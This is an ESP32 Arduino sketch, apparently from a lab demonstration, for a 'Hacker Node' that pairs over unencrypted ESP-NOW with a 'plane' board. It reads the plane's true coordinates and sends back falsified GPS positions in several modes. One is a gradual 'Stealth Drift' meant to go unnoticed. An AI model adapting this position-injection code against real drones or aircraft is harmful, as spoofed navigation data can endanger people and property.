#include <esp_now.h>
#include <WiFi.h>
#include <esp_wifi.h>

// MAC Address بتاع كارت الطيارة
uint8_t planeMacAddress[] = {0xB0, 0xB2, 0x1C, 0x9F, 0xDF, 0x14};

typedef struct PlaneData {
  float true_x;
  float true_y;
} PlaneData;

typedef struct AttackPacket {
  uint32_t timestamp;
  float hacked_x;
  float hacked_y;
  int mode;
} AttackPacket;

PlaneData receivedFromPlane = {5.0, 5.0};
AttackPacket packetToPlane;

int currentMode = 0;
float driftOffset = 0.0;

void OnDataRecv(const esp_now_recv_info_t *info, const uint8_t *incomingData, int len) {
  if (len == sizeof(PlaneData)) {
    memcpy(&receivedFromPlane, incomingData, sizeof(PlaneData));
    Serial.print("📩 [Plane Response] True Location: (");
    Serial.print(receivedFromPlane.true_x, 1);
    Serial.print(", ");
    Serial.print(receivedFromPlane.true_y, 1);
    Serial.println(")");
  }
}

void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_STA);

  // تثبيت قناة الواي فاي على Channel 1 للطرفين
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(false);

  if (esp_now_init() != ESP_OK) {
    Serial.println("❌ ESP-NOW Init Failed");
    return;
  }

  esp_now_register_recv_cb(OnDataRecv);

  esp_now_peer_info_t peerInfo = {};
  memcpy(peerInfo.peer_addr, planeMacAddress, 6);
  peerInfo.channel = 1;
  peerInfo.encrypt = false;

  if (esp_now_add_peer(&peerInfo) != ESP_OK) {
    Serial.println("❌ Failed to add Plane Peer");
  } else {
    Serial.println("✅ Plane Peer Registered!");
  }

  Serial.println("=========================================");
  Serial.println(" Hacker Node Active - Ready to Send Data ");
  Serial.println("=========================================");
}

void loop() {
  if (Serial.available() > 0) {
    char ch = Serial.read();
    if (ch >= '0' && ch <= '3') {
      currentMode = ch - '0';
      driftOffset = 0.0;
      Serial.print("\n>>> SWITCHED TO MODE: ");
      Serial.println(currentMode);
    }
  }

  packetToPlane.timestamp = millis();
  packetToPlane.mode = currentMode;

  switch (currentMode) {
    case 0: // Safe Mode
      packetToPlane.hacked_x = receivedFromPlane.true_x;
      packetToPlane.hacked_y = receivedFromPlane.true_y;
      break;

    case 1: // Instant Jump (+100m)
      packetToPlane.hacked_x = receivedFromPlane.true_x + 100.0;
      packetToPlane.hacked_y = receivedFromPlane.true_y + 100.0;
      break;

    case 2: // Offset (+30m)
      packetToPlane.hacked_x = receivedFromPlane.true_x + 30.0;
      packetToPlane.hacked_y = receivedFromPlane.true_y + 30.0;
      break;

    case 3: // Stealth Drift
      driftOffset += 0.8;
      packetToPlane.hacked_x = receivedFromPlane.true_x + driftOffset;
      packetToPlane.hacked_y = receivedFromPlane.true_y + driftOffset;
      break;
  }

  esp_now_send(planeMacAddress, (uint8_t *)&packetToPlane, sizeof(packetToPlane));

  Serial.print("[TX Mode "); Serial.print(currentMode);
  Serial.print("] Injected GPS -> X: "); Serial.print(packetToPlane.hacked_x, 1);
  Serial.print(" | Y: "); Serial.println(packetToPlane.hacked_y, 1);

  delay(200);
}